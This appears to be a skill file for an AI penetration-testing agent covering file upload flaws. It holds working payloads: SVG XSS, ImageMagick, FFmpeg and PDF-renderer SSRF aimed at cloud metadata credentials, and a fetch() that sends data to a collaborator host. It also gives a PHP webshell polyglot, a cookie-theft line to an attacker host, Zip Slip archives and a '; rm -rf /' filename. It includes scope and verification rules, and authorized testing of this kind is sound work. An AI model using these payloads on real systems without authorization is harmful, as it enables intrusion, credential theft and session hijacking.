---
name: hunt-file-upload
description: >
  Use when testing file upload, avatar/media import, document conversion, or archive extraction endpoints for extension/MIME/magic-byte bypasses, stored SVG XSS, DOCX XXE, ImageMagick/FFmpeg/Headless-Chrome SSRF, and Zip Slip / tar symlink traversal. Do not use for standalone LFI without upload (use hunt-lfi) or standalone XML API XXE (use hunt-xxe).
---

# File Upload Vulnerability Testing

## Objective

Identify and verify file upload, media-processing, PDF-rendering, and archive-extraction vulnerabilities leading to stored XSS, SSRF, XXE, or RCE.

## When To Use

- Profile picture, attachment, SVG/DOCX/XLSX/PDF import, or ZIP/TAR archive upload features.
- **Do NOT use when** testing direct path traversal without upload (use `hunt-lfi`) or direct XML API bodies (use `hunt-xxe`).

## Workflow Steps

## 9. FILE UPLOAD

### Content-Type Bypass
```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```

### File Upload Bypass Techniques (10 techniques)

| Attack | How | Prevention |
|---|---|---|
| Extension bypass | `shell.php.jpg`, `shell.pHp`, `shell.php5` | Allowlist + extract final extension |
| Null byte | `shell.php%00.jpg` | Sanitize null bytes |
| Double extension | `shell.jpg.php` | Only allow single extension |
| MIME spoof | Content-Type: image/jpeg with .php body | Validate magic bytes, not MIME header |
| Magic bytes prefix | Prepend `GIF89a;` to PHP code | Parse whole file, not just header |
| Polyglot | Valid as JPEG and PHP | Process as image lib, reject if invalid |
| SVG JavaScript | `<svg onload="...">` | Sanitize SVG or disallow entirely |
| XXE in DOCX | Malicious XML in Office ZIP | Disable external entities |
| ZIP slip | `../../../etc/passwd` in archive | Validate extracted paths |
| Filename injection | `; rm -rf /` in filename | Sanitize + use UUID names |

### Magic Bytes Reference

| Type | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

### Stored XSS via SVG
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

---

## ImageMagick / FFmpeg Exploitation

### ImageMagick SSRF / File Read (ImageTragick family + modern variants)
```bash
### Upload this as a .mvg or rename to .jpg/.png (magic bytes bypass)
### MVG SSRF payload — fetches internal URL during processing
cat > /tmp/ssrf.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'
pop graphic-context
EOF

### SVG SSRF (ImageMagick processes SVG remotely)
cat > /tmp/ssrf.svg << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB_HOST/imagemagick-ssrf" width="200" height="200"/>
</svg>
EOF

### WebP/AVIF processing bugs (modern surface — CVE-2023-4863)
### Upload a crafted WebP file targeting libwebp heap overflow
### Use: https://github.com/mistymntncop/CVE-2023-4863 PoC
```

### FFmpeg SSRF via HLS Playlist
```bash
### FFmpeg processes m3u8 playlists and fetches referenced segments
cat > /tmp/ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
EOF

### Also works with concat demuxer
cat > /tmp/concat.txt << 'EOF'
ffconcat version 1.0
file 'http://COLLAB_HOST/ffmpeg-ssrf'
EOF

### Test: upload .m3u8 or video file to any video processing endpoint
```

---

## Headless Chrome / PDF Generator SSRF

### HTML → PDF Converter Attacks
```bash
### Target: invoice generators, report exporters, screenshot services
### Inject HTML that causes headless Chrome to fetch internal resources

### SSRF via CSS import
PAYLOAD='<html><head><style>@import url("http://169.254.169.254/latest/meta-data/");</style></head><body>test</body></html>'

### SSRF via HTML iframe
PAYLOAD='<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1000" height="1000"></iframe></body></html>'

### Local file read
PAYLOAD='<html><body><iframe src="file:///etc/passwd" width="1000" height="1000"></iframe></body></html>'

### JavaScript execution (if sandbox not enforced)
PAYLOAD='<html><body><script>
fetch("http://COLLAB_HOST/chrome-rce?d=" + encodeURIComponent(document.documentElement.innerHTML));
</script></body></html>'

### Test: submit HTML to any /generate-pdf, /export, /screenshot, /report endpoint
curl -s -X POST "https://$TARGET/api/generate-pdf" \
  -H "Content-Type: application/json" \
  -d "{\"html\": \"$PAYLOAD\"}"
```

---

## Archive Extraction Attacks (Zip Slip / Symlink)

```bash
### Zip Slip — path traversal via archive filenames
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip

### Symlink attack — archive contains symlink to sensitive file
mkdir -p /tmp/sym_attack
ln -s /etc/passwd /tmp/sym_attack/innocent.txt
zip -ry /tmp/symlink.zip /tmp/sym_attack/

### TAR symlink attack
tar --create --file=/tmp/symlink.tar --dereference /tmp/sym_attack/

### Test: upload to any /import, /extract, /unzip endpoint
curl -s -X POST "https://$TARGET/api/import" \
  -F "file=@/tmp/zipslip.zip"
```

---

## Related Skills & Chains

- **`hunt-rce`** — File upload is the most common path to RCE on classic PHP/JSP/ASPX stacks once you find a directly-served upload directory or a deserializer-fed processor. Chain primitive: polyglot `GIF89a;<?php system($_GET['c']);?>` bypasses magic-byte check + `.phtml` extension bypasses allowlist → `GET /uploads/shell.phtml?c=id` → RCE; or PHP `phar://` upload to a sink calling `file_exists()` on the attacker-controlled path → PHP object deserialization → RCE.
- **`hunt-xxe`** — Office formats (DOCX/XLSX/PPTX), SVGs, and SOAP attachments are XML inside a ZIP — every upload-and-parse feature is a latent XXE candidate. Chain primitive: upload DOCX whose `[Content_Types].xml` or `word/document.xml` includes a parameter-entity DTD pointing at attacker-controlled DTD → blind XXE OOB file read → exfil `/etc/passwd` or `web.config` via the document parser.
- **`hunt-xss`** — SVGs, HTML files, and PDFs uploaded then served on the same origin are stored-XSS factories. Chain primitive: upload SVG with `<script>fetch('//attacker/?'+document.cookie)</script>` → victim views attachment at `app.target.com/uploads/x.svg` (same origin, not sandboxed) → cookie theft → ATO via session hijack.
- **`hunt-ssrf`** — Image-processing libraries (ImageMagick, ffmpeg) fetch remote URLs from inside the uploaded file. Chain primitive: upload an SVG/MVG with `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` or ffmpeg `concat:http://internal/...` → SSRF to AWS IMDS → cloud creds; the ImageTragick CVE-2016-3714 family is still alive on legacy farms.
- **`security-arsenal`** — Reach for the file-upload bypass tree: 10-row extension/MIME/magic-byte bypass table (double-ext, null-byte, case variants, `.phtml`/`.phar`/`.php5`/`.pht`, `.htaccess` upload to re-enable handlers, `web.config` upload on IIS), SVG/MVG/SVGZ payloads, DOCX-XXE templates, ZIP-slip path traversal in archives, polyglot generators.
- **`triage-validation`** — Apply the Reproducibility Gate. A file successfully uploaded but never served, never executed, never parsed by anything is not a finding — it's a write-only blob. Critical RCE requires the actual `whoami` round-trip from the uploaded shell; stored XSS requires the popup firing in a victim browser, not just the file existing on disk.

<!-- VULNIX-ADDED: .htaccess / web.config handler-reenable upload & Content-Disposition filename normalization -->
### `.htaccess` / `web.config` Handler Re-Enable & `Content-Disposition` Checks
- **Config-file upload when script extensions are blocked**: If `.php`/`.aspx` extensions are denied on Apache or IIS, test uploading `.htaccess` (`AddType application/x-httpd-php .jpg`) or `web.config` (IIS ASPX handler mapping) into the upload directory, then upload an image-extension payload.
- **Inline vs Attachment Serving Check**: Always inspect `Content-Disposition` and `Content-Security-Policy: sandbox` on the served file URL; `Content-Disposition: attachment` or `sandbox` neutralizes stored SVG/HTML XSS.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **Served/Executed/Parsed Proof**: HTTP `200 OK` on upload alone is NOT a finding. Prove the uploaded file is either (1) served inline on the target origin executing JS (`SVG`/`HTML` without `attachment`/sandbox), (2) executed server-side (`id` output), or (3) parsed by ImageMagick/FFmpeg/Chrome/DOCX (confirmed via OOB Collaborator hit).
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Use benign markers (`id`, `alert(document.domain)`, OOB tokens) instead of persistent webshells, and remove uploaded test files where possible.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Locates avatar, document, SVG, ZIP, and media upload endpoints and records storage URLs, `Content-Type` checks, and processing behavior.
- **test-agent:** Tests extension/MIME bypasses, polyglots, SVG XSS, XXE in DOCX/SVG, ZipSlip traversal, and path-traversal filenames (`../`) on test files.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: Stored XSS via Inline SVG Upload (CWE-434 / CWE-79)
- **Endpoint/Target**: `POST /api/v1/users/avatar` -> `GET /uploads/avatars/qa-123.svg`
- **Evidence**: Uploaded SVG with `Content-Type: image/svg+xml` was served inline on the primary origin without `Content-Disposition: attachment` or CSP `sandbox`, executing `alert(document.domain)`.
- **Severity**: High (CVSS 7.1) — Arbitrary JS execution on primary origin.
- **Reproduction Steps**:
  1. Upload `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>` to `POST /api/v1/users/avatar`.
  2. Open the returned `/uploads/avatars/qa-123.svg` URL in a browser.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
